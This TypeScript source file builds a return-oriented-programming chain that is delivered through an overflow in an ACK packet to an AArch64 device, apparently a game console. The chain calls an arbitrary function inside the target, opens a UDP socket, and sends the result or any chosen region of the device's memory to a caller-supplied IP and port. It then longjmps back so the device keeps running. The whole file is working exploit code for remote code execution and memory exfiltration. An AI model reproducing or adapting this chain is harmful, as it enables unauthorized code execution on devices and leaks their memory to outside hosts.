/**
 * Per-command one-shot ACK: a single self-contained ROP chain that calls
 * `fn(arg0..arg3)`, UDP-replies with the result (or any console memory), and
 * `longjmp`s back into the dispatcher so the console keeps running. Nothing
 * in it is read from, or left for, another ACK.
 */

import {
  MAIN_CONNECT_PLT,
  MAIN_G_ADD_X1_SP12,
  MAIN_G_BLR_X8,
  MAIN_G_CALL_X8_ZERO_X3,
  MAIN_G_ENTRY,
  MAIN_G_LDP_X0_X1,
  MAIN_G_LDR_X0_W1_SP,
  MAIN_G_LDR_X0_X8,
  MAIN_G_LDR_X8_X0_30,
  MAIN_G_MOV_X1_X19,
  MAIN_G_MOV_X3_X0,
  MAIN_G_SET_X0,
  MAIN_G_SIDEEFFECT_X8,
  MAIN_G_STORE_X0_X19,
  MAIN_G_STORE_X1_X19,
  MAIN_G_STP_X0_X1,
  MAIN_G_SUB_X8_X19,
  MAIN_G_ZERO_X4_X5,
  MAIN_LONGJMP_PLT,
  MAIN_RESUME_VA,
  MAIN_SEND_PLT,
  MAIN_SOCKET_PLT,
} from '../violet/index.ts';
import { Base, Chain } from '../rop/index.ts';
import { ackBuilderKwargs, buildAckBody, pokeU64, MAX_CHAIN_WORDS, type AckBuilderKwargs } from './overflow.ts';
import { MAX_REPLY_LEN, SCRATCH_OFF, declareScratchArena, sockaddrIn } from './bootstrap.ts';

const U64_MASK = (1n << 64n) - 1n;
function u64(v: bigint | number): bigint {
  const b = typeof v === 'number' ? BigInt(v) : v;
  return b & U64_MASK;
}
function neg64(v: bigint): bigint {
  return (-v) & U64_MASK;
}

export interface BuildCommandOneshotOptions {
  readonly scratch?: bigint;
  readonly sendAddr?: bigint;
  readonly sendLen?: number;
  readonly fnAbsolute?: boolean;
}

/**
 * Builds ONE self-contained ACK that calls `fn(arg0..arg3)` and UDP-replies.
 *
 * `sendAddr` defaults to `cmdBuf+0x28` (where `fn`'s return lands); pass any
 * console address to return live memory instead (a peek). `sendLen` defaults
 * to 8, up to `MAX_REPLY_LEN`. `fnAbsolute: false` (the default) calls
 * `mainBase + fnOffset`; `true` treats `fnOffset` as the exact call target
 * (e.g. an sdk address).
 */
export function buildCommandOneshot(
  mainBase: bigint,
  pcIp: string,
  port: number,
  fnOffset: bigint,
  args: readonly bigint[] = [],
  options: BuildCommandOneshotOptions = {},
): { kwargs: AckBuilderKwargs; chain: Chain } {
  const scratch = options.scratch ?? BigInt(SCRATCH_OFF);
  const fnAbsolute = options.fnAbsolute ?? false;
  if (fnOffset < 0n || (fnAbsolute && fnOffset === 0n)) {
    throw new RangeError(`fnOffset must be non-negative${fnAbsolute ? ' and non-zero when absolute' : ''}, got ${fnOffset}`);
  }
  const sendLen = options.sendLen ?? 8;
  if (sendLen < 1 || sendLen > MAX_REPLY_LEN) throw new RangeError(`sendLen must be 1..${MAX_REPLY_LEN}, got ${sendLen}`);
  if (args.length > 4) throw new RangeError(`at most 4 args are supported, got ${args.length}`);
  const argValues = [0n, 0n, 0n, 0n] as [bigint, bigint, bigint, bigint];
  args.forEach((v, i) => {
    argValues[i] = u64(v);
  });
  const [arg0, arg1, arg2, arg3] = argValues;

  const main = new Base('main', mainBase);
  const { layout: lay } = declareScratchArena(mainBase, scratch);
  const sockaddr = sockaddrIn(pcIp, port);
  const sockQ0 = new DataView(sockaddr.buffer).getBigUint64(0, true);
  const sockQ1 = new DataView(sockaddr.buffer).getBigUint64(8, true);
  const fnAddr = fnAbsolute ? u64(fnOffset) : main.at(fnOffset);
  const resultAddr = lay.cmdBuf + 0x28n;
  const sendAddrValue = options.sendAddr !== undefined ? u64(options.sendAddr) : resultAddr;
  const tmpScratch = lay.scratch + 0x300n; // the x3-loader's two harmless side-effect stores

  const chain = new Chain();

  // --- 1. Entry + F-capture, verbatim from the loader/keepalive shape ------
  chain.emit([main.at(MAIN_G_ZERO_X4_X5), 0n], ['oneshot sp_to_x1 next (0xc063ec; x1=F+0xc)', 'oneshot word1 (clobbered, dont-care)']);
  chain.emit([0n, main.at(MAIN_G_STORE_X1_X19)], ['oneshot 0xc063ec x29=word2 (junk)', 'oneshot 0xc063ec next=word3 (0x3c04b4)']);
  chain.emit([main.at(MAIN_G_SET_X0), 0xcn], ['oneshot 0x3c04b4 next (0x6ca910)', 'oneshot new x19=0xc']);
  chain.emit([main.at(MAIN_G_LDR_X8_X0_30), lay.jret + 0x68n - 0x30n], ['oneshot 0x6ca910 next (0x2b4104)', 'oneshot x0=&Jret+0x38']);
  chain.emit([main.at(MAIN_G_SUB_X8_X19), 0n], ['oneshot 0x2b4104 next (0x2d6e4)', 'oneshot spare']);
  chain.emit(
    [0n, main.at(MAIN_G_SUB_X8_X19), lay.jret + 0x00n - 0x18n, neg64(0x640n)],
    ['oneshot sub1 x29', 'oneshot sub1 next (0x2d6e4)', 'oneshot sub1 new x20=Jret+0x00-0x18', 'oneshot sub1 new x19=-0x640'],
  );
  chain.emit([0n, main.at(MAIN_G_SET_X0), tmpScratch, lay.jret + 0x58n], [
    'oneshot sub2 x29',
    'oneshot sub2 next (0x6ca910)',
    'oneshot sub2 new x20=tmp_scratch',
    'oneshot sub2 new x19=Jret+0x58',
  ]);
  chain.emit([main.at(MAIN_G_STORE_X0_X19), main.at(MAIN_RESUME_VA)], ['oneshot Jret+0x58 next (0x1751f0)', 'oneshot x0=RESUME_VA']);
  chain.emit([main.at(MAIN_G_SET_X0), 0n], ['oneshot Jret+0x58 next (0x6ca910; x3 call setup)', 'oneshot Jret+0x58 new x19=0']);

  // --- 2. Baked-constant 4-arg call: x3, x2, x1/x0, x8=fn -------------------
  chain.emit([main.at(MAIN_G_MOV_X3_X0), arg3], ['oneshot x3 loader frame: next (0x3efbf8)', 'oneshot x0=arg3']);
  chain.emit([main.at(MAIN_G_ENTRY), 0n, 0n, 0n], ['oneshot x3 frame: next (0x396c40)', 'oneshot x3 frame spare', 'oneshot x3 new x20', 'oneshot x3 new x19']);
  chain.emit([main.at(MAIN_G_LDP_X0_X1), arg2, 0n, 0n], ['oneshot x2 frame: next (0x28e458)', 'oneshot x2=arg2', 'oneshot x2 new x20', 'oneshot x2 new x19']);
  chain.emit(
    [arg0, arg1, main.at(MAIN_G_SIDEEFFECT_X8), resultAddr],
    ['oneshot x0=arg0', 'oneshot x1=arg1', 'oneshot args frame next (0x1f5804)', 'oneshot x19=CMD_BUF+0x28 (result slot)'],
  );
  chain.emit([main.at(MAIN_G_BLR_X8), fnAddr], ['oneshot call next (0x147450)', `oneshot x8=fn${fnAbsolute ? ' (absolute)' : '=base+fn_offset'}`]);
  chain.emit([main.at(MAIN_G_STORE_X0_X19), 0n], ['oneshot fn return next (0x1751f0)', 'oneshot spare']);
  chain.emit([main.at(MAIN_G_LDP_X0_X1), 0n], ['oneshot result store next (0x28e458)', 'oneshot new x19']);

  // --- 3. Stage sockaddr_in{pcIp:port} in scratch --------------------------
  chain.emit(
    [sockQ0, sockQ1, main.at(MAIN_G_STP_X0_X1), lay.sockaddr],
    ['oneshot sockaddr q0', 'oneshot sockaddr q1', 'oneshot sockaddr next (0x235e60)', 'oneshot sockaddr store addr'],
  );
  chain.emit([main.at(MAIN_G_ENTRY), 0n], ['oneshot sockaddr stp next (0x396c40)', 'oneshot sockaddr new x19=0']);

  // --- 4. Socket + Connect --------------------------------------------------
  chain.emit([main.at(MAIN_G_LDR_X0_W1_SP), 0n, 0n, lay.fdSlot], ['oneshot socket 0x396c40 next (0xe0e14)', 'oneshot socket x2=0', 'oneshot socket x20=0', 'oneshot socket x19=fd_slot']);
  chain.emit([2n, 2n, 0n, main.at(MAIN_G_SIDEEFFECT_X8)], ['oneshot socket x0=2 (AF_INET)', 'oneshot socket w1=2 (SOCK_DGRAM)', 'oneshot socket x29', 'oneshot socket next (0x1f5804)']);
  chain.emit([main.at(MAIN_G_BLR_X8), main.at(MAIN_SOCKET_PLT)], ['oneshot socket 0x1f5804 next (0x147450)', 'oneshot socket x8=Socket stub']);
  chain.emit([main.at(MAIN_G_STORE_X0_X19), 0n], ['oneshot socket 0x147450 next (0x1751f0)', 'oneshot socket spare']);
  chain.emit([main.at(MAIN_G_ENTRY), lay.sockaddr], ['oneshot socket 0x1751f0 next (0x396c40)', 'oneshot socket new x19=sockaddr']);
  chain.emit([main.at(MAIN_G_SIDEEFFECT_X8), 16n, 0n, lay.sockaddr], ['oneshot connect 0x396c40 next (0x1f5804)', 'oneshot connect x2=16', 'oneshot connect x20=0', 'oneshot connect x19=sockaddr']);
  chain.emit([main.at(MAIN_G_LDR_X0_X8), lay.fdSlot], ['oneshot connect 0x1f5804 next (0x1232f8)', 'oneshot connect x8=fd_slot']);
  chain.emit([main.at(MAIN_G_MOV_X1_X19), 0n], ['oneshot connect 0x1232f8 next (0xb6a340)', 'oneshot connect spare']);
  chain.emit([0n, main.at(MAIN_G_SIDEEFFECT_X8), 0n, 0n], ['oneshot connect x29', 'oneshot connect 0xb6a340 next (0x1f5804)', 'oneshot connect x20', 'oneshot connect x19=0']);
  chain.emit([main.at(MAIN_G_BLR_X8), main.at(MAIN_CONNECT_PLT)], ['oneshot connect 0x1f5804 next (0x147450)', 'oneshot connect x8=Connect stub']);
  chain.emit([main.at(MAIN_G_LDP_X0_X1), 0n], ['oneshot connect 0x147450 next (0x28e458; Send)', 'oneshot connect spare']);

  // --- 5. Send(fd, sendAddr, sendLen, 0) ------------------------------------
  chain.emit([0n, sendAddrValue, main.at(MAIN_G_ENTRY), 0n], ['oneshot send x0', 'oneshot send x1=send_addr', 'oneshot send next (0x396c40)', 'oneshot send x19']);
  chain.emit([main.at(MAIN_G_SIDEEFFECT_X8), BigInt(sendLen), 0n, 0n], ['oneshot send 0x396c40 next (0x1f5804)', 'oneshot send x2=send_len', 'oneshot send x20', 'oneshot send x19']);
  chain.emit([main.at(MAIN_G_LDR_X0_X8), lay.fdSlot], ['oneshot send 0x1f5804 next (0x1232f8)', 'oneshot send x8=fd_slot']);
  chain.emit([main.at(MAIN_G_SIDEEFFECT_X8), 0n], ['oneshot send 0x1232f8 next (0x1f5804)', 'oneshot send spare']);
  chain.emit([main.at(MAIN_G_CALL_X8_ZERO_X3), main.at(MAIN_SEND_PLT)], ['oneshot send 0x1f5804 next (0x583a0c)', 'oneshot send x8=Send stub']);
  chain.emit([main.at(MAIN_G_LDP_X0_X1), 0n], ['oneshot send 0x583a0c next (0x28e458; return)', 'oneshot send spare']);

  // --- 6. longjmp(Jret, 1) --------------------------------------------------
  chain.emit([lay.jret, 1n, main.at(MAIN_G_SIDEEFFECT_X8), 0n], ['oneshot return x0=Jret', 'oneshot return x1=1', 'oneshot return next (0x1f5804)', 'oneshot return x19']);
  chain.emit([main.at(MAIN_G_BLR_X8), main.at(MAIN_LONGJMP_PLT)], ['oneshot return 0x1f5804 next (0x147450)', 'oneshot return x8=longjmp PLT']);
  chain.emit([0n, 0n], ['oneshot return 0x147450 next (never returns)', 'oneshot return spare']);

  chain.assertMaxWords(MAX_CHAIN_WORDS);

  const body = buildAckBody({ chainWords: chain.words, savedFp: 0x4343434343434343n, savedLr: main.at(MAIN_G_ADD_X1_SP12) });
  pokeU64(body, 0x23c, lay.jret + 0x68n);
  pokeU64(body, 0x234, lay.jret + 0x68n - 0x18n);

  return { kwargs: ackBuilderKwargs(body), chain };
}

